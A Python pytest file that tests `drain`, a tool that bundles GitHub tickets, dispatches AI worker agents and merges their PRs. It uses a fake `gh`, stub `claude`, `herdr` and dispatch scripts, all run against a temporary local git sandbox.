"""Tests for `drain`. Seam: the command line, `drain.py [--once] [--max n]
[--bundle-max k] [--anchor n] [--repo path]`, run as a subprocess against a real
git repo with a bare origin, a fake `gh` (a JSON state file), a stub `claude`
that answers the bundle chooser, a stub `implement-dispatch` that claims the
bundle and builds as the worker would (commit, push, PR), a stub `herdr` that
reports the worker's status, and a stub `merge-cleanup`. Each case is a queue
in, labels / merges / summary out. `HOME` and the global git config are the
test's own, so no case reads the real ones. A last group tests the wait on a
worker in-process, since a three-hour clock has no command-line witness, and one
`excerpt` case, since the fake `gh` cannot offer a natively unblocked empty
ticket.
"""

import contextlib
import importlib.util
import json
import os
import pathlib
import re
import select
import shutil
import signal
import subprocess
import sys
import time
import types
from pathlib import Path

import pytest

HERE = str(Path(__file__).absolute().parent)
# What `drain` ends every issue comment with, so the worker brief's ticket render skips it.
STATUS_TAIL = "\n\n<!-- agent-status -->"
DRAIN = str(Path(HERE, "drain.py"))
sys.path.insert(0, HERE)

FAKE_GH = r"""#!/usr/bin/env python3
import json, os, re, sys
path = os.environ["FAKE_STATE"]
state = json.load(open(path))
args = sys.argv[1:]
def save():
    json.dump(state, open(path, "w"))
def out(value):
    print(json.dumps(value))
def opt(name):
    return args[args.index(name) + 1] if name in args else None
def names(issue):
    return [dict(name=x) for x in issue["labels"]]
if args[:2] == ["issue", os.environ.get("FAIL_VERB")] or (
        args[:2] == ["issue", "view"] and args[2] in os.environ.get("FAIL_VIEW", "").split()):
    sys.stderr.write("fake gh: injected failure\n"); sys.exit(1)
if args[:2] == ["api", "user"]:
    print(state["login"])
elif args[0] == "api" and re.search(r"/issues/\d+/comments$", args[-1]):
    # a PR's comments, each with its id (its place in `pr_comments`) and drain's login as author
    n = re.search(r"/issues/(\d+)/comments$", args[-1]).group(1)
    out([[dict(id=i, user=dict(login=state["login"]), body=b)
          for i, (p, b) in enumerate(state.get("pr_comments", [])) if p == n]])
elif args[:3] == ["api", "-X", "PATCH"]:
    if os.environ.get("PR_COMMENT_FAIL"):
        sys.stderr.write("fake gh: pr comment refused\n"); sys.exit(1)
    state["pr_comments"][int(re.search(r"comments/(\d+)$", args[3]).group(1))][1] = opt("-f")[len("body="):]
    save()
elif args[:1] == ["api"] and re.search(r"/pulls/\d+/files", args[-1]):
    out([[dict(filename="drain/drain.py")]])
elif args[0] == "api":
    url = args[-1]
    m = re.search(r"/issues/(\d+)(/parent)?$", url)
    events = re.search(r"/issues/(\d+)/events$", url)
    if events:
        # The closing event carries the commit that closed the issue, or none for a close by hand.
        if os.environ.get("FAIL_EVENTS"):
            sys.stderr.write("fake gh: events refused\n"); sys.exit(1)
        issue = state["issues"][events.group(1)]
        out([[dict(event="closed", commit_id=issue.get("closed_by"))] if issue["state"] == "closed" else []])
    elif "--paginate" in args:
        label = re.search(r"labels=([^&]+)", url).group(1)
        issues = [dict(number=int(n), title=i["title"], body=i["body"], state="open", labels=names(i),
                       assignees=[dict(login=a) for a in i.get("assignees", [])])
                  for n, i in state["issues"].items()
                  if (i["state"] == "open" or n in os.environ.get("STALE_LISTING", "").split())
                  and (label in i["labels"] or (label == "in-progress" and n in os.environ.get("STALE_LABELS", "").split()))]
        if label == "ready-for-agent":  # LAG_LISTING: that many reads answer empty, as GitHub does just after a relabel
            state["ready_reads"] = state.get("ready_reads", 0) + 1
            save()
            if state["ready_reads"] <= int(os.environ.get("LAG_LISTING", 0)):
                issues = []
        for t in os.environ.get("TAKE_AFTER_PICK", "").split() if label == "ready-for-agent" else []:
            if "ready-for-agent" in state["issues"][t]["labels"]:
                state["issues"][t]["labels"].remove("ready-for-agent")
                state["issues"][t]["labels"].append("in-progress")
                save()
        out([issues])
    elif m and m.group(2):
        if m.group(1) in os.environ.get("FAIL_PARENT", "").split():  # a transient failure, not a 404
            sys.stderr.write("fake gh: parent read failed (HTTP 502)\n"); sys.exit(1)
        parent = state["issues"][m.group(1)].get("parent")
        if parent is None:
            sys.stderr.write("gh: Not Found (HTTP 404)\n"); sys.exit(1)
        out(dict(number=parent, repository_url="https://api.github.com/repos/" + re.search(r"repos/([^/]+/[^/]+)/issues", url).group(1), state=state["issues"][str(parent)]["state"], labels=names(state["issues"][str(parent)])))
    elif m:
        issue = state["issues"][m.group(1)]
        out(dict(number=int(m.group(1)), state=issue["state"], title=issue["title"], body=issue["body"], labels=names(issue)))
elif args[:2] == ["issue", "edit"]:
    issue = state["issues"][args[2]]
    for i, a in enumerate(args):
        v = args[i + 1] if i + 1 < len(args) else None
        if a == "--add-label" and v not in issue["labels"]:
            issue["labels"].append(v)
        if a == "--remove-label" and v in issue["labels"]:
            issue["labels"].remove(v)
        if a == "--add-assignee":
            issue.setdefault("assignees", []).append("me")
        if a == "--remove-assignee" and "me" in issue.get("assignees", []):
            issue["assignees"].remove("me")
    save()
elif args[:2] == ["issue", "comment"] and args[2] in [str(p["number"]) for p in state["prs"].values()]:
    # a comment on a PR: the tracker posts it through `issue comment`, which GitHub serves for both
    if os.environ.get("PR_COMMENT_FAIL"):
        sys.stderr.write("fake gh: pr comment refused\n"); sys.exit(1)
    state.setdefault("pr_comments", []).append([args[2], opt("--body")])
    save()
    mover = os.environ.get("MOVE_ON_COMMENT")  # main moves once, just after the first PR comment
    if mover and not os.path.exists(mover + ".moved"):
        open(mover + ".moved", "w").close()
        import subprocess
        subprocess.run(["git", "-C", mover, "commit", "-q", "--allow-empty", "-m", "moved"], check=True)
        subprocess.run(["git", "-C", mover, "push", "-q", "origin", "HEAD:main"], check=True)
elif args[:2] == ["issue", "comment"]:
    state.setdefault("comments", []).append([args[2], opt("--body")])
    save()
elif args[:2] == ["issue", "view"]:
    issue = state["issues"][args[2]]
    if args[2] in os.environ.get("STALE_VIEW", "").split() and opt("--json") == "state,labels,comments":
        # resumable()'s reread, the one read GitHub has not caught up on
        issue = dict(issue, state="open", labels=issue["labels"] + ["in-progress"])
    out({"state": issue["state"], "labels": names(issue), "title": issue["title"], "body": issue["body"],
         "comments": [dict(body=b) for n, b in state.get("comments", []) if n == args[2]]})
elif args[:2] == ["pr", "list"] and opt("--base"):
    # the PRs merged into an integration branch: state["merged_prs"] maps a branch to their bodies
    out([dict(body=b) for b in state.get("merged_prs", {}).get(opt("--base"), [])])
elif args[:2] == ["pr", "list"]:
    if os.environ.get("FAIL_PR_LIST"):
        sys.stderr.write("fake gh: pr list failed\n"); sys.exit(1)
    pr = state["prs"].get(opt("--head"))
    out([dict(number=pr["number"], url=pr["url"])] if pr and not pr.get("merged") else [])
elif args[:2] == ["pr", "view"]:
    pr = next(p for b, p in state["prs"].items() if args[2] in (b, str(p["number"])))
    # `STATUS_SEQ` ("UNKNOWN UNKNOWN CLEAN"): one state per `pr view`, the last repeating.
    seq = os.environ.get("STATUS_SEQ", "").split()
    if seq:
        pr["status"] = seq[min(pr.get("reads", 0), len(seq) - 1)]
        pr["reads"] = pr.get("reads", 0) + 1
        save()
    lag = int(os.environ.get("RERUN_LAG", 0))  # reads that still show the replaced red run
    if state.get("reruns") and pr.get("lagged", 0) < lag:
        pr["lagged"] = pr.get("lagged", 0) + 1
        save()
        state["reruns"] = []  # shown as before the re-run, for this read only
    green = state.get("reruns") and not os.environ.get("RERUN_FAILS")
    if green:
        pr["status"] = "CLEAN"  # the re-run went green, so GitHub reads the PR CLEAN
    sibling = []  # `SIBLING_READS`: a second job still running for this many reads
    if pr.get("sib", 0) < int(os.environ.get("SIBLING_READS", 0)) and not state.get("reruns"):
        pr["sib"] = pr.get("sib", 0) + 1
        save()
        sibling = [dict(__typename="CheckRun", name="slow", status="IN_PROGRESS", conclusion="")]
    out({"isDraft": pr["draft"], "mergeStateStatus": pr["status"], "state": "OPEN",
         "statusCheckRollup": sibling + [dict(__typename="CheckRun", name="gate", status="COMPLETED",
                                    detailsUrl=os.environ.get("CHECK_URL", "https://github.com/o/r/actions/runs/777/job/1"),
                                    conclusion="SUCCESS" if green else os.environ.get("CHECK_CONCLUSION", "SUCCESS"))],
         "headRefOid": pr["head"], "url": pr["url"], "number": pr["number"],
         "closingIssuesReferences": [dict(number=n) for n in pr["closes"]], "body": pr.get("body", ""),
         "baseRefName": "main", "mergeCommit": {"oid": "m" + pr["head"]}})
elif args[:2] == ["run", "rerun"]:
    # `RERUN_FAILS` makes the re-run red again; `RERUN_REFUSED` makes the call itself fail
    if os.environ.get("RERUN_REFUSED"):
        sys.stderr.write("fake gh: rerun refused\n"); sys.exit(1)
    assert "--failed" in args
    state.setdefault("reruns", []).append(args[2])
    state.setdefault("sib_at_rerun", state["prs"][next(iter(state["prs"]))].get("sib", 0))
    save()
elif args[:2] == ["pr", "merge"]:
    branch = next(b for b, p in state["prs"].items() if str(p["number"]) == args[2])
    pr = state["prs"][branch]
    assert opt("--match-head-commit") == pr["head"], "head moved"
    refused = pr.get("base_refusals", 0)
    if refused < int(os.environ.get("BASE_MODIFIED", 0)):
        pr["base_refusals"] = refused + 1
        save()
        sys.stderr.write("GraphQL: Base branch was modified. Review and try the merge again.\n"); sys.exit(1)
    pr["merged"] = True
    other = os.environ.get("MOVE_MAIN_ON_MERGE")  # a second clone lands a commit on origin's main, as a real merge does
    if other:
        import subprocess
        for cmd in (["pull", "-q", "--ff-only", "origin", "main"], ["commit", "-q", "--allow-empty", "-m", "merge " + args[2]],
                    ["push", "-q", "origin", "HEAD:main"]):
            subprocess.run(["git", "-C", other, *cmd], check=True)
    for n in pr["closes"]:
        state["issues"][str(n)]["state"] = "closed"
    state.setdefault("merged", []).append([pr["closes"], pr["head"]])
    save()
else:
    sys.stderr.write("fake gh: unhandled %r\n" % args); sys.exit(2)
"""

# The visual judge (#2087) is the same `claude -p` stub, told apart by its prompt:
# JUDGE_SAY (the whole answer, verbatim), JUDGE_FAIL (exit 1); by default `pass` for every pair.
# The bundle chooser: one `claude -p` turn. Answers `drain bundle:` with the
# anchor and the tickets in TAKE. Knobs: CHOOSER_FAIL (exit 1), CHOOSER_SAY (the
# whole answer, verbatim), CHOOSER_SLEEP.
STUB_CLAUDE = r"""#!/usr/bin/env python3
import json, os, re, sys, time
prompt = sys.argv[sys.argv.index("-p") + 1]
env = os.environ
if "visual judge" in prompt:  # the merge's visual check (#2087): one verdict per pair
    with open(env["JUDGE_LOG"], "a") as f:
        f.write(json.dumps({"prompt": prompt, "argv": sys.argv[1:]}) + "\n")
    if env.get("JUDGE_SLEEP"):
        time.sleep(30)
    if env.get("JUDGE_FAIL"):
        sys.exit(1)
    names = re.findall(r"^- (\S+): base ", prompt, re.M)
    print(env.get("JUDGE_SAY") or "looked.\n" + "\n".join("verdict %s: pass" % n for n in names))
    sys.exit(0)
if "extra runs judge" in prompt:  # the merge's extra runs (#2211): which ones the diff triggers
    with open(env["EXTRA_JUDGE_LOG"], "a") as f:
        f.write(json.dumps({"prompt": prompt, "argv": sys.argv[1:]}) + "\n")
    if env.get("EXTRA_JUDGE_FAIL"):
        sys.exit(1)
    print(env.get("EXTRA_SAY") or "read it.\nextra runs: 0")
    sys.exit(0)
anchor = re.search(r"#(\d+) is the anchor", prompt).group(1)
with open(env["CHOOSER_LOG"], "a") as f:
    f.write(json.dumps({"n": anchor, "prompt": prompt, "argv": sys.argv[1:]}) + "\n")
if env.get("CHOOSER_SLEEP"):
    time.sleep(30)
if env.get("CHOOSER_FAIL"):
    sys.exit(1)
print(env.get("CHOOSER_SAY") or "thinking...\ndrain bundle: " + " ".join([anchor] + env.get("TAKE", "").split()))
"""

# Acts as `implement-dispatch` and then as the worker it starts: claims every
# ticket named, makes the worktree and branch (refusing, like the real one, when
# either exists), then builds and opens the PR. Knobs: FAIL_TICKETS (the lead
# ticket gets a worker that never opens a PR), LIGHT (it lands directly: tickets
# closed, no PR), DISPATCH_REFUSE, DRAFT_TICKETS, STATUS (merge state),
# NO_ANCHOR / UNCLOSED (what the PR's closing keywords leave out), EXTRA_CLOSE
# (tickets the PR closes that were never in the bundle), RESET_TO_OLD (build on
# the commit before main's tip), SPEC_SLICES (what a `--spec` dispatch's run
# claims and its PR closes beside the spec), PR_AGENTS (the `AGENTS.md` the PR
# commits in place of main's), SEAM_AT (the PR body's lines after its
# `Closes`, `{head}` standing for the PR's head), DOOR (the body's door line,
# two-way unless set; empty leaves it out).
STUB_DISPATCH = r"""#!/usr/bin/env python3
import json, os, subprocess, sys
env, argv = os.environ, sys.argv[1:]
repo = argv[argv.index("--repo") + 1]
spec = "--spec" in argv
if "--await-slot" in argv:  # waits for room, dispatching nothing
    with open(env["DISPATCH_LOG"] + ".await", "a") as f:
        f.write(json.dumps(argv) + "\n")
    if int(env.get("AWAIT_BOUND_TIMES", "0")) >= open(env["DISPATCH_LOG"] + ".await").read().count("\n"):
        sys.stderr.write("implement-dispatch: still no room after 1800s: 28 implement sessions are live\n"); sys.exit(69)
    if env.get("AWAIT_FAIL"):
        sys.stderr.write("implement-dispatch: herdr agent list failed or timed out, so the live implement sessions cannot be counted\n"); sys.exit(1)
    sys.exit(0)
if spec:  # a spec run: the spec itself, then the slices (SPEC_SLICES) its run claims
    n = argv[argv.index("--spec") + 1]
    tickets = [n] + env.get("SPEC_SLICES", "").split()
else:
    tickets = [a for a in argv if a.isdigit()]
    n = str(min(int(t) for t in tickets))
with open(env["DISPATCH_LOG"], "a") as f:
    f.write(json.dumps({"n": n, "tickets": tickets, "argv": argv}) + "\n")
if int(env.get("AT_CAP_TIMES", "0")) >= open(env["DISPATCH_LOG"]).read().count("\n"):
    sys.stderr.write("implement-dispatch: 28 implement sessions are live, at the cap of 28; dispatch again when one lands\n"); sys.exit(69)
if env.get("DISPATCH_REFUSE"):
    sys.stderr.write("implement-dispatch: no herdr server is running (herdr status)\n"); sys.exit(1)
branch = ("spec-" if spec else "implement-") + n
wt = os.path.join(repo, ".claude", "worktrees", branch)
resume = "--resume" in argv
if resume and (not os.path.isdir(wt) or env.get("RESUME_REFUSE")):
    sys.stderr.write("implement-dispatch: no kept workspace to resume: %s\n" % wt); sys.exit(1)
if os.path.exists(wt) and not resume:
    sys.stderr.write("implement-dispatch: %s already exists\n" % wt); sys.exit(1)
if env.get("READ_FAIL_TICKETS") and n in env["READ_FAIL_TICKETS"].split():
    left = int(env.get("READ_FAIL_TIMES", "99"))
    seen = open(env["DISPATCH_LOG"]).read().count('"n": "%s"' % n)
    if seen <= left:  # the first READ_FAIL_TIMES dispatches of this ticket fail their read
        sys.stderr.write("implement-dispatch: could not read #%s's body to check its blockers: timed out after 15s (after 3 tries)\n" % n)
        sys.exit(75)
st = json.load(open(env["FAKE_STATE"]))
for t in tickets + env.get("EXTRA_CLOSE", "").split():
    issue = st["issues"][t]
    if "ready-for-agent" in issue["labels"]:
        issue["labels"].remove("ready-for-agent")
    if "in-progress" not in issue["labels"]:
        issue["labels"].append("in-progress")
    issue.setdefault("assignees", []).append("me")
if env.get("LIGHT"):
    for t in tickets:
        st["issues"][t]["state"] = "closed"
if env.get("NOTE_EXTRA"):
    st.setdefault("comments", []).append([n, env["NOTE_EXTRA"]])
json.dump(st, open(env["FAKE_STATE"], "w"))
if not resume:
    subprocess.run(["git", "worktree", "add", "-q", "--no-track", "-b", branch, wt, "origin/main"], cwd=repo, check=True)
if env.get("DISPATCH_FAIL_AFTER_CLAIM"):
    sys.stderr.write("herdr agent start failed after the workspace exists\n"); sys.exit(1)
if env.get("LIGHT"):  # the light tier pushes to main; MOOT tickets are closed by hand, with no commit
    open(os.path.join(wt, "light-%s.txt" % n), "w").write("landed\n")
    subprocess.run(["git", "add", "."], cwd=wt, check=True)
    # A commit carries `Closes #t` for every ticket it landed; a MOOT ticket has none.
    trailers = "".join("\nCloses #%s" % t for t in tickets if t not in env.get("MOOT", "").split())
    subprocess.run(["git", "commit", "-q", "-m", "light %s\n%s" % (n, trailers)], cwd=wt, check=True)
    subprocess.run(["git", "push", "-q", "origin", "HEAD:" + ("refs/heads/side" if env.get("OFF_MAIN") else "main")],
                   cwd=wt, check=True)
    sha = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=wt, text=True).strip()
    st = json.load(open(env["FAKE_STATE"]))
    for t in tickets:  # HAND: the trailer did not fire, so a hand closed it: no commit on its closed event
        if t not in env.get("MOOT", "").split() and t not in env.get("HAND", "").split():
            st["issues"][t]["closed_by"] = "1" * 40 if env.get("BOGUS") else sha
    json.dump(st, open(env["FAKE_STATE"], "w"))
    if env.get("LATER"):  # another ticket's commit lands after this one's
        open(os.path.join(wt, "later.txt"), "w").write("later\n")
        subprocess.run(["git", "add", "."], cwd=wt, check=True)
        subprocess.run(["git", "commit", "-q", "-m", "later"], cwd=wt, check=True)
        subprocess.run(["git", "push", "-q", "origin", "HEAD:main"], cwd=wt, check=True)
if env.get("LIGHT") or n in env.get("FAIL_TICKETS", "").split():
    sys.exit(0)
os.chdir(wt)
if env.get("RESET_TO_OLD"):
    subprocess.run(["git", "reset", "-q", "--hard", "HEAD~1"], check=True)
open("work-%s.txt" % n, "w").write("built\n")
if env.get("PR_AGENTS"):
    open("AGENTS.md", "w").write(env["PR_AGENTS"])
subprocess.run(["git", "add", "."], check=True)
subprocess.run(["git", "commit", "-q", "--allow-empty", "-m", "build %s" % n], check=True)
subprocess.run(["git", "push", "-q", "-f", "origin", "HEAD:" + branch], check=True)
head = subprocess.check_output(["git", "rev-parse", "HEAD"], text=True).strip()
closes = ([] if env.get("NO_ANCHOR") else [int(n)]) + [int(t) for t in tickets if t != n and not env.get("UNCLOSED")]
closes += [int(t) for t in env.get("EXTRA_CLOSE", "").split()]
st = json.load(open(env["FAKE_STATE"]))
st["prs"][branch] = {"number": 100 + int(n), "url": "https://example.test/pull/%d" % (100 + int(n)),
                     "head": head, "closes": closes, "draft": n in env.get("DRAFT_TICKETS", "").split(),
                     "status": env.get("STATUS", "CLEAN")}
st["prs"][branch]["body"] = "Closes #%s\n\n%s\n%s\n" % (
    n, env.get("DOOR", "Door: two-way: nothing"), env.get("SEAM_AT", "").replace("{head}", head))
if env.get("PR_ON_PROMPT"):  # built, but the PR is not up until the worker is prompted
    st.setdefault("held_prs", {})[branch] = st["prs"].pop(branch)
json.dump(st, open(env["FAKE_STATE"], "w"))
for t in env.get("TAKE_AFTER_BUILD", "").split():  # another worker claims it while this one builds
    st = json.load(open(env["FAKE_STATE"]))
    st["issues"][t]["labels"] = ["ready-for-agent", "in-progress"]
    json.dump(st, open(env["FAKE_STATE"], "w"))
"""

# Stands in for herdr. `agent get` answers for the worker: HERDR_STATUS (default
# idle), HERDR_WORKING_POLLS (that many `working` answers first), HERDR_GONE
# (agent_not_found), HERDR_DOWN (any other failure), HERDR_FLAKY (that many
# failures first), HERDR_HANG (`agent get` sleeps past the timeout),
# HERDR_HOLD_FILE (`working` for as long as that file exists), CLOSE_AT / CLOSE_ISSUES (the
# issues named close when that many polls have been answered, as a spec run closing them does).
# Every call is logged.
STUB_HERDR = r"""#!/usr/bin/env python3
import json, os, sys
args = sys.argv[1:]
env = os.environ
with open(env["HERDR_LOG"], "a") as f:
    f.write(json.dumps(args) + "\n")
if args[:2] == ["agent", "prompt"] and env.get("PR_ON_PROMPT"):
    st = json.load(open(env["FAKE_STATE"]))
    st["prs"].update(st.pop("held_prs", {}))
    json.dump(st, open(env["FAKE_STATE"], "w"))
if args[:2] == ["agent", "list"]:
    print(json.dumps({"result": {"agents": json.loads(env.get("HERDR_AGENTS", "[]"))}}))
if args[:2] == ["agent", "get"]:
    if env.get("HERDR_HANG"):
        import time; time.sleep(60)
    flaky = env["HERDR_LOG"] + ".flaky"
    failed = int(open(flaky).read()) if os.path.exists(flaky) else 0
    if env.get("HERDR_DOWN") or failed < int(env.get("HERDR_FLAKY", 0)):
        open(flaky, "w").write(str(failed + 1))
        sys.stderr.write("herdr: no server\n"); sys.exit(1)
    if env.get("HERDR_GONE"):
        sys.stderr.write(json.dumps({"error": {"code": "agent_not_found", "message": "not found"}}) + "\n"); sys.exit(1)
    counter = env["HERDR_LOG"] + ".polls"
    seen = int(open(counter).read()) if os.path.exists(counter) else 0
    open(counter, "w").write(str(seen + 1))
    if env.get("CLOSE_AT") and seen == int(env["CLOSE_AT"]):  # the spec run finishes: these issues close
        st = json.load(open(env["FAKE_STATE"]))
        for t in env.get("CLOSE_ISSUES", "").split():
            st["issues"][t]["state"] = "closed"
        json.dump(st, open(env["FAKE_STATE"], "w"))
    held = os.path.exists(env.get("HERDR_HOLD_FILE", "/nonexistent"))
    status = "working" if held or seen < int(env.get("HERDR_WORKING_POLLS", 0)) else env.get("HERDR_STATUS", "idle")
    print(json.dumps({"result": {"agent": {"agent_status": status, "pane_id": "w9:p1"}}}))
"""

STUB_CLEANUP = """#!/bin/sh
echo "$@" >> "$CLEANUP_LOG"
[ -z "$CLEANUP_FAIL" ] || { echo "cleanup exploded" >&2; exit 1; }
"""


def write(path, text, mode=0o644):
    with Path(path).open("w") as f:
        f.write(text)
    Path(path).chmod(mode)


def read(path):
    with Path(path).open() as f:
        return f.read()


SPEC = {
    "labels": ["ready-for-agent", "spec"],
    "body": "the spec\n## Blocked by\n\n- None\n",
}


class Sandbox:
    """A repo, a bare origin, stubs on PATH and an isolated HOME."""

    def __init__(self, tmp_path):
        self.tmp = tmp_path
        t = str(tmp_path)
        self.home = str(Path(t, "home"))
        Path(self.home).mkdir()
        write(
            str(Path(self.home, ".gitconfig")),
            "[user]\n\tname = t\n\temail = t@example.test\n",
        )
        self.env = {
            **os.environ,
            "HOME": self.home,
            "GIT_CONFIG_GLOBAL": str(Path(self.home, ".gitconfig")),
            "GIT_CONFIG_NOSYSTEM": "1",
            "XDG_CONFIG_HOME": str(Path(self.home, "xdg")),
            # no test reads the real checkout's origin; `machinery()` overrides
            "RUN_HOLD_REPO": "no/machinery",
        }
        self.bin = str(Path(t, "bin"))
        Path(self.bin).mkdir()
        for name, body in (
            ("gh", FAKE_GH),
            ("claude", STUB_CLAUDE),
            ("merge-cleanup", STUB_CLEANUP),
            ("herdr", STUB_HERDR),
            ("implement-dispatch", STUB_DISPATCH),
        ):
            write(Path(self.bin, name), body, 0o755)
        self.origin = str(Path(t, "origin.git"))
        self.repo = str(Path(t, "repo"))
        self.git(t, "init", "-q", "--bare", "-b", "main", self.origin)
        self.git(t, "clone", "-q", self.origin, self.repo)
        self.git(self.repo, "checkout", "-q", "-b", "main")
        write(Path(self.repo, "README"), "x\n")
        self.git(self.repo, "add", ".")
        self.git(self.repo, "commit", "-qm", "init")
        write(Path(self.repo, "marker"), "m\n")
        self.git(self.repo, "add", ".")
        self.git(self.repo, "commit", "-qm", "marker")
        self.git(self.repo, "push", "-q", "origin", "main")
        self.git(self.repo, "remote", "set-head", "origin", "main")
        self.set_origin("me/repo")
        self.set_seam("true")
        self.state_path = str(Path(t, "state.json"))
        self.dispatch_log = str(Path(t, "claude.log"))
        self.cleanup_log = str(Path(t, "cleanup.log"))
        self.herdr_log = str(Path(t, "herdr.log"))
        self.seam_log = str(Path(t, "seam.log"))
        self.chooser_log = str(Path(t, "chooser.log"))
        self.write_state({})

    def set_seam(self, seam, narrowed=None, listing=None):
        """Commit to main an `AGENTS.md` whose § End-to-end seam declares
        `seam`, and a `Narrowed` line when `narrowed` is given: what
        `selector_check.py command` reads for every merge's run."""
        text = f"## End-to-end seam\n\n- **Seam**: `{seam}`\n- **Blind to**: the live editor\n"
        if narrowed:
            text += f"- **Narrowed**: `{narrowed}`\n"
        if listing:
            text += f"- **Listing**: `{listing}`\n"
        write(Path(self.repo, "AGENTS.md"), text)
        self.git(self.repo, "add", ".")
        self.git(self.repo, "commit", "-q", "--allow-empty", "-m", "seam")
        self.git(self.repo, "push", "-q", "origin", "main")

    def git(self, cwd, *args):
        return subprocess.run(
            ["git", *args],
            cwd=cwd,
            check=True,
            capture_output=True,
            text=True,
            env=self.env,
        ).stdout.strip()

    def set_origin(self, slug, serves=None):
        """origin reads as github.com/<slug> but fetches from the bare repo: its URL is a path
        ending `github.com/<slug>.git`, a symlink to the bare repo. (`git remote get-url`, which the
        shared helper reads, applies `insteadOf`, so a rewrite would hide the slug.)"""
        link = Path(self.origin).parent / "hosts" / "github.com" / f"{slug}.git"
        link.parent.mkdir(parents=True, exist_ok=True)
        if os.path.lexists(link):
            link.unlink()
        link.symlink_to(serves or self.origin)
        self.git(self.repo, "remote", "set-url", "origin", str(link))

    def write_state(self, issues, prs=None, comments=None, login="me"):
        full = {
            str(n): {
                "title": f"ticket {n}",
                "state": "open",
                "body": "## Blocked by\n\n- None\n",
                "labels": ["ready-for-agent"],
                **i,
            }
            for n, i in issues.items()
        }
        self.save(
            {
                "login": login,
                "issues": full,
                "prs": prs or {},
                "comments": comments or [],
            }
        )

    def save(self, st):
        write(self.state_path, json.dumps(st))

    def state(self):
        """The fake tracker's state, each issue comment without the status marker it ends
        with; `raw_state` keeps it."""
        st = self.raw_state()
        st["comments"] = [
            [n, b.removesuffix(STATUS_TAIL)] for n, b in st.get("comments", [])
        ]
        return st

    def raw_state(self):
        return json.loads(read(self.state_path))

    def drain_env(self, env=None):
        return {
            **self.env,
            "PATH": self.bin + os.pathsep + os.environ["PATH"],
            "FAKE_STATE": self.state_path,
            "DISPATCH_LOG": self.dispatch_log,
            "CLEANUP_LOG": self.cleanup_log,
            "HERDR_LOG": self.herdr_log,
            "SEAM_LOG": self.seam_log,
            "CHOOSER_LOG": self.chooser_log,
            "JUDGE_LOG": str(Path(self.tmp, "judge.log")),
            "EXTRA_JUDGE_LOG": str(Path(self.tmp, "extra-judge.log")),
            "DRAIN_POLL_SECONDS": "0.05",
            "DRAIN_FRONTIER_RETRY_SECONDS": "0.05",
            "FRONTIER_SETTLE_SECONDS": "0.05",
            "DRAIN_IDLE_GRACE_SECONDS": "0.3",
            "DRAIN_SPEC_WALL_CLOCK_SECONDS": "20",
            "DRAIN_LOG_DIR": str(Path(self.tmp, "logs")),
            **(env or {}),
        }

    def drain(self, *argv, env=None):
        return subprocess.run(
            [sys.executable, DRAIN, "--repo", self.repo, *argv],
            capture_output=True,
            text=True,
            env=self.drain_env(env),
        )

    def drain_live(self, *argv, env=None):
        """Start drain and hand back the process, its stdout a pipe to read while it runs."""
        return subprocess.Popen(
            [sys.executable, DRAIN, "--repo", self.repo, *argv],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=self.drain_env(env),
        )

    def ended_lines(self, result):
        return [x for x in result.stdout.splitlines() if x.startswith("bundle ended:")]

    def dispatch_runs(self):
        """The `implement-dispatch` calls, one per bundle started."""
        return (
            [json.loads(line) for line in read(self.dispatch_log).splitlines()]
            if Path(self.dispatch_log).exists()
            else []
        )

    def chooser_runs(self):
        return (
            [json.loads(line) for line in read(self.chooser_log).splitlines()]
            if Path(self.chooser_log).exists()
            else []
        )

    def herdr_calls(self):
        return (
            [json.loads(line) for line in read(self.herdr_log).splitlines()]
            if Path(self.herdr_log).exists()
            else []
        )

    def worktree(self, n):
        return str(Path(self.repo, ".claude", "worktrees", f"implement-{n}"))

    def labels(self, n):
        return self.state()["issues"][str(n)]["labels"]

    def handed_comment(self, n):
        return [
            b
            for i, b in self.state()["comments"]
            if i == str(n) and "could not land" in b
        ]

    def spec_state(self, slices=(2, 3), extra=None):
        """A spec parent in the `spec` bucket is a bundle in its own right:
        drain starts it with `implement-dispatch --spec` and merges the
        integration PR its run reports. The stub dispatch claims `SPEC_SLICES`
        as the spec run would and its PR closes them with the spec."""
        self.write_state(
            {1: SPEC, **{n: {"parent": 1} for n in slices}, **(extra or {})}
        )

    def seam_runs(self):
        return (
            [x.rstrip() for x in read(self.seam_log).splitlines()]
            if Path(self.seam_log).exists()
            else []
        )

    def lockfile_repo(self, lock=True, where=""):
        """A main with `package-lock.json` (or not) in the `where` directory,
        and an `npm` stub on PATH whose `ci` makes `node_modules` in its cwd and
        logs the call; the seam command logs `seam` only when
        `<where>/node_modules` is there."""
        write(
            str(Path(self.bin, "npm")),
            '#!/bin/sh\necho "npm $*" >> "$SEAM_LOG"\ntest "$NPM_RED" = 1 && exit 1\n'
            'test "$1" = ci && mkdir node_modules\n',
            0o755,
        )
        if lock:
            Path(self.repo, where).mkdir(parents=True, exist_ok=True)
            write(Path(self.repo, where, "package-lock.json"), "{}\n")
            self.git(self.repo, "add", ".")
            self.git(self.repo, "commit", "-qm", "lockfile")
            self.git(self.repo, "push", "-q", "origin", "main")
        self.set_seam(
            f'test -d {Path(where, "node_modules")!s} && echo seam >> "$SEAM_LOG"'
        )


@pytest.fixture(autouse=True)
def no_spec_runs(tmp_path_factory, monkeypatch):
    """An empty spec-run cache for every test: `slices_working` reads the run files, and
    the real `~/.cache/spec-run` holds hundreds, one parse each per poll. A test that
    needs a run file sets its own."""
    monkeypatch.setenv("SPEC_RUN_CACHE_DIR", str(tmp_path_factory.mktemp("spec-run")))


@pytest.fixture
def sb(tmp_path):
    return Sandbox(tmp_path)


def test_once_builds_checks_merges_and_cleans_up(sb):
    sb.write_state({1: {}, 2: {}})
    r = sb.drain("--once")
    assert r.returncode == 0, r.stderr
    st = sb.state()
    assert [m[0] for m in st["merged"]] == [[1]]
    assert sb.labels(2) == ["ready-for-agent"]
    assert "implement-1" in read(sb.cleanup_log)
    assert (
        "merged:\n  #1  https://example.test/pull/101  m" + st["merged"][0][1]
        in r.stdout
    )


def test_the_chooser_is_run_in_auto_permission_mode(sb):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once")
    assert sb.chooser_runs()[0]["argv"][2:] == ["--permission-mode", "auto"]


def test_the_build_is_dispatched_under_the_drain_controller_and_its_agent_is_looked_up_by_name(
    sb,
):
    sb.write_state({1: {}, 2: {}})
    sb.drain("--once")
    assert sb.dispatch_runs()[0]["argv"] == [
        "--repo",
        sb.repo,
        "--controller",
        "drain",
        "1",
    ]
    assert ["agent", "get", "repo-1"] in sb.herdr_calls()


